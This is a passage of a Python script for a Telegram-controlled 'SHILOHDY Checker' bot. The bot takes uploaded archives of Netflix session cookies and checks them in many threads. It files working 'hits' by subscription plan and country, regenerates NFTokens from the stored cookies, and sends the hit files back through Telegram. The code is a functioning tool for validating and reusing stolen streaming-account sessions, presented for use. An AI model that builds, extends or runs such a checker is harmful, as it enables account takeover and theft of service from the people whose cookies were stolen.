    return {
        "inline_keyboard": [
            [
                {"text": "▶ Run Check", "callback_data": "run_check"},
                {"text": "📂 Load Hits", "callback_data": "hits_menu:ALL:0"},
            ],
            [
                {"text": f"✨ Effect: {eff_label}", "callback_data": "effects_menu"},
                {"text": "📊 VPS Status", "callback_data": "vps_status"},
            ],
            [
                {"text": f"🌍 {state.get('country', 'ALL')}", "callback_data": "country_cycle"},
                {"text": f"⚡ {state.get('threads', DEFAULT_THREADS)}T", "callback_data": "threads_cycle"},
                {"text": "🔄 Refresh", "callback_data": "refresh_tokens"},
            ],
        ]
    }

def _effects_keyboard(active_key):
    rows = []
    row = []
    for key, (label, _) in MESSAGE_EFFECT_PRESETS.items():
        mark = "✓ " if key == active_key else ""
        row.append({"text": f"{mark}{label}", "callback_data": f"set_effect:{key}"})
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([{"text": "⬅ Back", "callback_data": "back_main"}])
    return {"inline_keyboard": rows}

def _hits_browser_keyboard(files, plan_filter, page, page_size=6):
    total = len(files)
    max_page = max(0, (total - 1) // page_size)
    page = max(0, min(page, max_page))
    chunk = files[page * page_size:(page + 1) * page_size]

    rows = []
    plan_buttons = [{"text": "ALL", "callback_data": "hits_menu:ALL:0"}]
    for p in HIT_PLAN_FOLDERS:
        short = "Ads" if p == "Standard with ads" else p
        plan_buttons.append({"text": short, "callback_data": f"hits_menu:{quote(p)}:0"})
    rows.append(plan_buttons[:3])
    rows.append(plan_buttons[3:])

    for idx, item in enumerate(chunk):
        abs_idx = page * page_size + idx
        label = f"📄 [{item['plan'][:3]}] {item['name'][:28]}"
        rows.append([{"text": label, "callback_data": f"load_hit:{quote(plan_filter or 'ALL')}:{page}:{abs_idx}"}])

    nav = []
    if page > 0:
        nav.append({"text": "◀ Prev", "callback_data": f"hits_menu:{quote(plan_filter or 'ALL')}:{page - 1}"})
    if page < max_page:
        nav.append({"text": "Next ▶", "callback_data": f"hits_menu:{quote(plan_filter or 'ALL')}:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "⬅ Back", "callback_data": "back_main"}])
    return {"inline_keyboard": rows}

def _is_authorized(chat_id):
    allowed_raw = os.environ.get("TELEGRAM_ALLOWED_USERS", "").strip()
    if not allowed_raw:
        return True
    allowed = {x.strip() for x in allowed_raw.split(",") if x.strip()}
    return str(chat_id) in allowed

def _count_hits_tree():
    summary = {}
    for p in HIT_PLAN_FOLDERS:
        d = os.path.join(RESULTS_ROOT, "hits", p)
        summary[p] = len([f for f in os.listdir(d) if os.path.isfile(os.path.join(d, f))]) if os.path.isdir(d) else 0
    return summary

def _refresh_stored_hit_tokens(config):
    refreshed_count = 0
    hits_root = os.path.join(RESULTS_ROOT, "hits")
    for p in HIT_PLAN_FOLDERS:
        folder = os.path.join(hits_root, p)
        if not os.path.isdir(folder):
            continue
        for fname in os.listdir(folder):
            fpath = os.path.join(folder, fname)
            if not os.path.isfile(fpath):
                continue
            with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                text = f.read()
            exp_match = re.search(r"Valid Till \(UTC\):\s*(.+)", text)
            current_meta = {"token": "cached", "expires_at_utc": exp_match.group(1).strip()} if exp_match else None
            if not is_nftoken_expiring_or_expired(current_meta):
                continue
            bundles = extract_netflix_cookie_bundles(text)
            if not bundles:
                continue
            cdict = bundles[0].get("cookies") or {}
            new_tok, _ = create_nftoken(cdict, attempts=2, force_refresh=True)
            if has_usable_nftoken(new_tok):
                text = re.sub(r"NFToken:\s*\S+", f"NFToken: {new_tok['token']}", text)
                text = re.sub(r"Valid Till \(UTC\):\s*.+", f"Valid Till (UTC): {new_tok['expires_at_utc']}", text)
                write_text_file_safely(fpath, text)
                refreshed_count += 1
    return refreshed_count

def _download_telegram_file(bot_token, file_id, dest_path):
    meta = requests.get(f"https://api.telegram.org/bot{bot_token}/getFile", params={"file_id": file_id}, timeout=20).json()
    file_path = (meta.get("result") or {}).get("file_path")
    if not file_path:
        return False
    content = requests.get(f"https://api.telegram.org/file/bot{bot_token}/{file_path}", timeout=60).content
    os.makedirs(os.path.dirname(dest_path), exist_ok=True)
    with open(dest_path, "wb") as f:
        f.write(content)
    return True

def _format_check_animation(frame, counts, plans, total, country, threads, done=False):
    processed = counts.get("processed", 0)
    pct = int((processed / total) * 100) if total else 100
    filled = max(0, min(12, int((pct / 100) * 12)))
    bar = "█" * filled + "░" * (12 - filled)
    header = "✅ <b>Check Complete</b>" if done else f"{frame} <b>Checking Cookies...</b>"
    plan_line = " | ".join(f"{p[:3]}:{plans.get(p, 0)}" for p in HIT_PLAN_FOLDERS)
    return (
        f"{header}\n"
        f"<code>[{bar}] {pct}% ({processed}/{total})</code>\n"
        f"<b>Hits:</b> <code>{counts.get('hits', 0)}</code> | "
        f"<b>Dead:</b> <code>{counts.get('dead', 0)}</code> | "
        f"<b>Skip:</b> <code>{counts.get('skipped_free', 0) + counts.get('skipped_on_hold', 0)}</code>\n"
        f"<b>Plans:</b> <code>{plan_line}</code>\n"
        f"<b>Filter:</b> <code>{html.escape(country)}</code> | <b>Threads:</b> <code>{threads}</code>"
    )

def _run_animated_check(bot_token, chat_id, source_path, state, config):
    effect_id = MESSAGE_EFFECT_PRESETS.get(state.get("effect_key", "fire"), ("", ""))[1] or None
    status_msg = send_telegram(
        bot_token,
        chat_id,
        f"{SPINNER_FRAMES[0]} <b>Preparing check...</b>",
        message_effect_id=effect_id,
    )
    msg_id = ((status_msg or {}).get("result") or {}).get("message_id")
    last_edit = [0.0]

    def _on_progress(frame, counts, plans, total):
        now = time.time()
        if not msg_id or (now - last_edit[0]) < 1.2:
            return
        last_edit[0] = now
        edit_telegram_message(
            bot_token,
            chat_id,
            msg_id,
            _format_check_animation(frame, counts, plans, total, state["country"], state["threads"], done=False),
        )

    res = check_cookies(
        source_path,
        num_threads=state["threads"],
        config=config,
        country_filter=state["country"],
        progress_cb=_on_progress,
        message_effect_id=effect_id,
    )
    final_text = _format_check_animation(
        "✅", res["counts"], res["plans"], res["total"], state["country"], state["threads"], done=True
    )
    if msg_id:
        edit_telegram_message(bot_token, chat_id, msg_id, final_text, reply_markup=_main_menu_keyboard(state))
    else:
        send_telegram(bot_token, chat_id, final_text, reply_markup=_main_menu_keyboard(state), message_effect_id=effect_id)

def run_telegram_ui_loop(config):
    tg = (config.get("notifications") or {}).get("telegram") or {}
    bot_token = (tg.get("bot_token") or "").strip()
    if not bot_token:
        print("TELEGRAM_BOT_TOKEN not set; running health server only.")
        return

    setup_bot_commands(bot_token)
    state = {
        "country": os.environ.get("DEFAULT_COUNTRY", "ALL").strip().upper() or "ALL",
        "threads": DEFAULT_THREADS,
        "effect_key": "fire",
    }
    country_cycle = ("ALL", "IN", "US", "BR", "GB")
    thread_cycle = (20, 40, 80, 120)
    offset = 0

    while True:
        try:
            resp = requests.get(
                f"https://api.telegram.org/bot{bot_token}/getUpdates",
                params={"offset": offset, "timeout": 30},
                timeout=40,
            ).json()
            if not resp.get("ok"):
                time.sleep(3)
                continue
            for upd in resp.get("result", []):
                offset = upd["update_id"] + 1
                cb = upd.get("callback_query")
                if cb:
                    chat_id = cb["message"]["chat"]["id"]
                    msg_id = cb["message"]["message_id"]
                    if not _is_authorized(chat_id):
                        continue
                    data = cb.get("data", "")
                    requests.post(f"https://api.telegram.org/bot{bot_token}/answerCallbackQuery", json={"callback_query_id": cb["id"]}, timeout=10)
                    effect_id = MESSAGE_EFFECT_PRESETS.get(state["effect_key"], ("", ""))[1] or None

                    if data == "back_main":
                        edit_telegram_message(bot_token, chat_id, msg_id, "<b>SHILOHDY Checker UI</b>", reply_markup=_main_menu_keyboard(state))
                    elif data == "effects_menu":
                        edit_telegram_message(bot_token, chat_id, msg_id, "<b>Select Button Message Effect</b>", reply_markup=_effects_keyboard(state["effect_key"]))
                    elif data.startswith("set_effect:"):
                        key = data.split(":", 1)[1]
                        if key in MESSAGE_EFFECT_PRESETS:
                            state["effect_key"] = key
                        label, eff = MESSAGE_EFFECT_PRESETS[state["effect_key"]]
                        send_telegram(bot_token, chat_id, f"Effect active: <b>{label}</b>", message_effect_id=eff or None)
                        edit_telegram_message(bot_token, chat_id, msg_id, "<b>SHILOHDY Checker UI</b>", reply_markup=_main_menu_keyboard(state))
                    elif data == "country_cycle":
                        idx = (country_cycle.index(state["country"]) + 1) % len(country_cycle) if state["country"] in country_cycle else 0
                        state["country"] = country_cycle[idx]
                        edit_telegram_message(bot_token, chat_id, msg_id, f"Country: <b>{state['country']}</b>", reply_markup=_main_menu_keyboard(state))
                    elif data == "threads_cycle":
                        idx = (thread_cycle.index(state["threads"]) + 1) % len(thread_cycle) if state["threads"] in thread_cycle else 0
                        state["threads"] = thread_cycle[idx]
                        edit_telegram_message(bot_token, chat_id, msg_id, f"Threads: <b>{state['threads']}</b>", reply_markup=_main_menu_keyboard(state))
                    elif data == "vps_status":
                        counts = _count_hits_tree()
                        total_files = len(list_hit_files())
                        lines = [f"<b>VPS Hits ({RESULTS_ROOT}/hits) — {total_files} file(s)</b>"] + [f"• {k}: <code>{v}</code>" for k, v in counts.items()]
                        edit_telegram_message(bot_token, chat_id, msg_id, "\n".join(lines), reply_markup=_main_menu_keyboard(state))
                    elif data.startswith("hits_menu:"):
                        _, plan_q, page_s = data.split(":", 2)
                        plan_f = unquote_plan = requests.utils.unquote(plan_q)
                        page_n = int(page_s or 0)
                        files = list_hit_files(plan_filter=None if plan_f == "ALL" else plan_f, country_filter=state["country"])
                        text = f"<b>Hit Files ({plan_f})</b> — {len(files)} found" if files else f"No hit files found under <code>{RESULTS_ROOT}/hits</code>."
                        edit_telegram_message(bot_token, chat_id, msg_id, text, reply_markup=_hits_browser_keyboard(files, plan_f, page_n))
                    elif data.startswith("load_hit:"):
                        _, plan_q, page_s, idx_s = data.split(":", 3)
                        plan_f = requests.utils.unquote(plan_q)
                        files = list_hit_files(plan_filter=None if plan_f == "ALL" else plan_f, country_filter=state["country"])
                        idx_n = int(idx_s)
                        if 0 <= idx_n < len(files):
                            item = files[idx_n]
                            with open(item["path"], "r", encoding="utf-8", errors="ignore") as f:
                                content = f.read()
                            send_telegram(
                                bot_token,
                                chat_id,
                                f"📄 <b>{html.escape(item['rel'])}</b>",
                                file_name=item["name"],
                                file_content=content,
                                message_effect_id=effect_id,
                            )
                        else:
                            send_telegram(bot_token, chat_id, "Hit file not found (list refreshed).")
                    elif data == "refresh_tokens":
                        n = _refresh_stored_hit_tokens(config)
                        send_telegram(bot_token, chat_id, f"Refreshed <b>{n}</b> expired NFToken file(s).", message_effect_id=effect_id)
                    elif data == "run_check":
                        threading.Thread(
                            target=_run_animated_check,
                            args=(bot_token, chat_id, HITS_WATCH_DIR, state, config),
                            daemon=True,
                        ).start()
                    continue

                msg = upd.get("message") or {}
                chat_id = (msg.get("chat") or {}).get("id")
                if not chat_id or not _is_authorized(chat_id):
                    continue

                doc = msg.get("document")
                if doc and doc.get("file_name", "").lower().endswith((".zip", ".txt", ".json")):
                    fname = os.path.basename(doc["file_name"])
                    saved_path = os.path.join(HITS_WATCH_DIR, fname)
                    if _download_telegram_file(bot_token, doc["file_id"], saved_path):
                        target = saved_path
                        if fname.lower().endswith(".zip"):
                            target, files = extract_zip_into_vps(saved_path)
                            send_telegram(bot_token, chat_id, f"Extracted <b>{len(files)}</b> file(s) to <code>{target}</code>.")
                        threading.Thread(
                            target=_run_animated_check,
                            args=(bot_token, chat_id, target, state, config),
                            daemon=True,
                        ).start()
                    continue

                text = (msg.get("text") or "").strip()
                if text.startswith("/start"):
                    send_telegram(bot_token, chat_id, "<b>SHILOHDY Checker UI</b>\nSend a <code>.zip</code> or <code>.txt</code> file or use the buttons below.", reply_markup=_main_menu_keyboard(state))
                elif text.startswith("/hits"):
                    files = list_hit_files(country_filter=state["country"])
                    send_telegram(bot_token, chat_id, f"<b>Hit Files</b> — {len(files)} found", reply_markup=_hits_browser_keyboard(files, "ALL", 0))
                elif text.startswith("/effects"):
                    send_telegram(bot_token, chat_id, "<b>Select Button Message Effect</b>", reply_markup=_effects_keyboard(state["effect_key"]))
                elif text.startswith("/country"):
                    parts = text.split(maxsplit=1)
                    state["country"] = (parts[1].strip().upper() if len(parts) > 1 else "ALL")
                    send_telegram(bot_token, chat_id, f"Country set to <b>{state['country']}</b>")
                elif text.startswith("/threads"):
                    parts = text.split(maxsplit=1)
                    if len(parts) > 1 and parts[1].strip().isdigit():
                        state["threads"] = max(1, min(MAX_THREADS, int(parts[1].strip())))
                    send_telegram(bot_token, chat_id, f"Threads set to <b>{state['threads']}</b>")
                elif text.startswith("/refresh"):
                    n = _refresh_stored_hit_tokens(config)
                    send_telegram(bot_token, chat_id, f"Refreshed <b>{n}</b> expired NFToken file(s).")
                elif text.startswith("/status"):
                    counts = _count_hits_tree()
                    lines = [f"<b>VPS Hits ({RESULTS_ROOT}/hits)</b>"] + [f"• {k}: <code>{v}</code>" for k, v in counts.items()]
                    send_telegram(bot_token, chat_id, "\n".join(lines))
                elif text.startswith("/check"):
                    threading.Thread(
                        target=_run_animated_check,
                        args=(bot_token, chat_id, HITS_WATCH_DIR, state, config),
                        daemon=True,
                    ).start()
        except Exception:
            time.sleep(3)

# ----------------------------------------------------------------------
# Render.com HTTP Health Check Server
# ----------------------------------------------------------------------
class _HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"status":"ok","service":"shilohdy-checker"}')

    def log_message(self, format, *args):
        return

def start_health_server():
    host = os.environ.get("HEALTH_HOST", "0.0.0.0")
    port = _env_int("PORT", 10000)
    server = ThreadingHTTPServer((host, port), _HealthHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server

def main():
    create_base_folders()
    cleanup_stale_temp_files()
    config, config_source = load_config()
    print_config_summary(config, config_source)

    if os.environ.get("PORT") or os.environ.get("RENDER") or os.environ.get("TELEGRAM_BOT_TOKEN"):
        start_health_server()
        run_telegram_ui_loop(config)
        return

    check_for_updates()
    cookie_path = input("\nEnter path to cookie folder, zip, or single cookie file: ").strip()
    if not cookie_path or not os.path.exists(cookie_path):
        print("Invalid path. Exiting.")
        return
    country = (input("Country filter (ALL, IN, US, etc. [ALL]): ").strip() or "ALL").upper()
    try:
        threads = int(input(f"Enter number of threads (default {DEFAULT_THREADS}): ") or DEFAULT_THREADS)
        if threads < 1 or threads > MAX_THREADS:
            raise ValueError
    except Exception:
        threads = DEFAULT_THREADS
    check_cookies(cookie_path, threads, config, country_filter=country)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped by user.")
